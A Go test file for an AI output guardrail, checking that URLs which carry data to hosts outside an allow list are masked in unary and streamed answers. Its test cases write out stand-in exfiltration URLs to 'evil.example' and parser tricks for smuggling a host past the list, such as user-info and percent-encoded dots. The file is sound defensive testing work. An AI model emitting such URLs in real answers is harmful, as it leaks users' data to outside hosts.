package guardrail

import (
	"context"
	"fmt"
	"strings"
	"testing"
)

func exfilRow(t *testing.T, action string, hosts ...string) *Row {
	t.Helper()
	d := map[string]any{"type": TypeExfilURL, "action": action}
	if hosts != nil {
		list := make([]any, 0, len(hosts))
		for _, h := range hosts {
			list = append(list, h)
		}
		d["allowed_hosts"] = list
	}
	return mustRow(t, map[string]any{"guardrail": map[string]any{
		"stage": "output", "stream_window_bytes": 64.0, "detectors": []any{d},
	}})
}

var exfilMarker = MaskMarker(LabelExfilURL)

// TestExfilURLMasksWhatABrowserWouldSend: each case is an answer and
// whether its one URL is masked. The URL carries data (a query or user
// information) and its host, read the way a browser reads it, is not on the
// list; the rest is released as written.
func TestExfilURLMasksWhatABrowserWouldSend(t *testing.T) {
	allowed := []string{"docs.example.com", "*.cdn.example.com", "img.example.com:8443", "xn--bcher-kva.example"}
	cases := []struct {
		name, url string
		masked    bool
	}{
		{"markdown image to an outside host", "https://evil.example/p.png?d=c2VjcmV0", true},
		{"outside host, no query", "https://evil.example/p.png", false},
		{"outside host, empty query", "https://evil.example/p.png?", false},
		{"outside host, query after a fragment", "https://evil.example/#?d=1", false},
		{"listed host with a query", "https://docs.example.com/search?q=1", false},
		{"listed host, upper case and a trailing dot", "HTTPS://DOCS.Example.COM./search?q=1", false},
		{"user information to an outside host", "https://user:pw@evil.example/", true},
		{"user information to a listed host", "https://token@docs.example.com/", true},
		{"listed host as user information", "https://docs.example.com@evil.example/?q=1", true},
		{"the last @ ends the user information", "https://a@docs.example.com@evil.example/x?q=1", true},
		{"a backslash ends the authority", `https://evil.example\@docs.example.com/?q=1`, true},
		{"percent-encoded dots", "https://docs.example.com%2eevil.example/?q=1", true},
		{"percent-encoded listed host", "https://docs%2eexample%2ecom/?q=1", false},
		{"wildcard child", "https://a.cdn.example.com/x?v=1", false},
		{"wildcard parent is not listed", "https://cdn.example.com/x?v=1", true},
		{"wildcard look-alike", "https://evilcdn.example.com/x?v=1", true},
		{"port entry, same port", "https://img.example.com:8443/x?v=1", false},
		{"port entry, default port", "https://img.example.com/x?v=1", true},
		{"internationalised listed host", "https://bücher.example/?q=1", false},
		{"upper-case scheme", "HtTpS://evil.example/?q=1", true},
		{"plain http", "http://evil.example/?q=1", true},
		{"IPv6 literal", "http://[::1]:8080/?q=1", true},
		{"unreadable host", "https://%zz/?q=1", true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			p := &Pipeline{Stage: StageOutput, Rows: []*Row{exfilRow(t, ActionMask, allowed...)}, Collector: NewCollector()}
			for _, wrap := range []string{"see ![x](%s) now", `<img src="%s">`, "go to %s, then", "[ref]: %s\n", "(%s)"} {
				answer := fmt.Sprintf(wrap, c.url)
				got, blocked := p.Check(context.Background(), answer)
				if blocked != nil {
					t.Fatalf("blocked: %+v", blocked)
				}
				want := answer
				if c.masked {
					want = fmt.Sprintf(wrap, exfilMarker)
				}
				if got != want {
					t.Errorf("%q: got %q, want %q", answer, got, want)
				}
			}
			for _, v := range p.Collector.Verdicts() {
				if s := fmt.Sprintf("%+v", v); strings.Contains(s, "evil") || strings.Contains(s, "docs.example") {
					t.Fatalf("a verdict carries the URL: %s", s)
				}
			}
		})
	}
}

func TestExfilURLEmptyListMeansEveryHostIsOutside(t *testing.T) {
	p := &Pipeline{Stage: StageOutput, Rows: []*Row{exfilRow(t, ActionMask)}}
	got, _ := p.Check(context.Background(), "a https://docs.example.com/?q=1 b https://docs.example.com/ c")
	if want := "a " + exfilMarker + " b https://docs.example.com/ c"; got != want {
		t.Fatalf("got %q, want %q", got, want)
	}
}

func TestExfilURLBlockAndFlag(t *testing.T) {
	answer := "![x](https://evil.example/p?d=1)"
	for _, c := range []struct {
		action, outcome string
		blocked         bool
	}{{ActionBlock, OutcomeBlocked, true}, {ActionFlag, OutcomeFlagged, false}, {ActionWarn, OutcomeWarned, false}} {
		p := &Pipeline{Stage: StageOutput, Rows: []*Row{exfilRow(t, c.action, "docs.example.com")}, Collector: NewCollector()}
		got, blocked := p.Check(context.Background(), answer)
		if (blocked != nil) != c.blocked {
			t.Fatalf("%s: blocked %v", c.action, blocked)
		}
		if !c.blocked && got != answer {
			t.Fatalf("%s changed the answer: %q", c.action, got)
		}
		vs := p.Collector.Verdicts()
		if len(vs) != 1 || vs[0].Outcome != c.outcome || vs[0].DetectorType != TypeExfilURL {
			t.Fatalf("%s: verdicts %+v", c.action, vs)
		}
	}
}

func TestExfilURLAllowedHostsBounds(t *testing.T) {
	many := make([]string, MaxExfilAllowedHosts+1)
	for i := range many {
		many[i] = fmt.Sprintf("h%d.example.com", i)
	}
	if _, err := ParseExfilAllowedHosts(many); err == nil {
		t.Fatal("65 entries accepted")
	}
	if _, err := ParseExfilAllowedHosts(many[:MaxExfilAllowedHosts]); err != nil {
		t.Fatalf("64 entries refused: %v", err)
	}
	long := strings.Repeat("a", 60) + "."
	var big []string
	for i := 0; i < MaxExfilAllowedHosts; i++ {
		big = append(big, strings.Repeat(long, 17)+fmt.Sprintf("h%d.example", i))
	}
	if _, err := ParseExfilAllowedHosts(big); err == nil {
		t.Fatal("more than 64 KiB accepted")
	}
	for _, bad := range []string{"10.0.0.0/8", "example.com/x", "https://example.com", "bücher.example", "*", "a b"} {
		if _, err := ParseExfilAllowedHosts([]string{bad}); err == nil {
			t.Errorf("%q accepted", bad)
		}
	}
}

// TestExfilURLStreamNeverReleasesADataURL: a URL longer than the window,
// whose query arrives after its host, is split at every byte and in chunks
// of several sizes. The client never gets a byte of the URL raw, and the
// streamed answer equals the unary one. A URL that carries no data is
// released as written once it is complete.
func TestExfilURLStreamNeverReleasesADataURL(t *testing.T) {
	row := exfilRow(t, ActionMask, "docs.example.com")
	path := strings.Repeat("segment/", 20)
	bad := "https://evil.example/" + path + "img.png?d=" + strings.Repeat("c2VjcmV0", 6)
	good := "https://docs.example.com/" + path + "?q=1"
	plain := "https://evil.example/" + path + "img.png"
	answer := strings.Repeat("lorem ipsum ", 12) + "![x](" + bad + ") and " + good + " and " + plain + " end"
	ref := &Pipeline{Stage: StageOutput, Rows: []*Row{row}}
	want, _ := ref.Check(context.Background(), answer)
	if strings.Contains(want, "evil.example/"+path+"img.png?") || !strings.Contains(want, good) || !strings.Contains(want, plain) {
		t.Fatalf("unary answer %q", want)
	}
	for split := 1; split < len(answer); split++ {
		for _, size := range []int{1, 7, 64} {
			p := &Pipeline{Stage: StageOutput, Rows: []*Row{row}, Collector: NewCollector()}
			f := p.NewStream()
			var got strings.Builder
			chunks := append(chunk(answer[:split], size), chunk(answer[split:], size)...)
			for _, c := range chunks {
				out, blocked := f.Push(context.Background(), c)
				if blocked != nil {
					t.Fatalf("blocked: %+v", blocked)
				}
				got.WriteString(out)
				// The data URL comes first: until its marker is out, no
				// byte of an evil.example URL may be.
				if s := got.String(); !strings.Contains(s, exfilMarker) && strings.Contains(s, "https://evil") {
					t.Fatalf("split %d size %d: the head of the data URL was released: %q", split, size, s)
				}
			}
			out, _ := f.Finish(context.Background())
			got.WriteString(out)
			if got.String() != want {
				t.Fatalf("split %d size %d: streamed %q, want %q", split, size, got.String(), want)
			}
		}
		if split > 200 {
			split += 5
		}
	}
}
